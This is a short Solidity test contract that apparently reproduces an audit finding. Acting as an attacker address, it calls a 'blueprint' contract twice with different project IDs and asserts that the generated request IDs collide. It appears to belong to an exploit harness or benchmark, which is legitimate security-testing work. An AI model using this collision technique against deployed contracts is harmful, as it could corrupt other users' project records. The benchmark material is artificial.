// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L10_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        vm.startPrank(attacker);

        bytes32 p1 = bytes32(uint256(0x1111));
        bytes32 p2 = bytes32(uint256(0x2222));
        string memory recParam = "recParam";
        string memory url1 = "https://a.com";
        string memory url2 = "https://b.com";

        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(p1, recParam, url1);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(p2, recParam, url2);
        vm.stopPrank();

        assertEq(req1, req2, "requestIDs did not collide");

        (, bytes32 stored1, ) = blueprint.getProjectInfo(p1);
        (, bytes32 stored2, ) = blueprint.getProjectInfo(p2);
        assertEq(stored1, stored2, "project requestProposalIDs differ");
    }
}
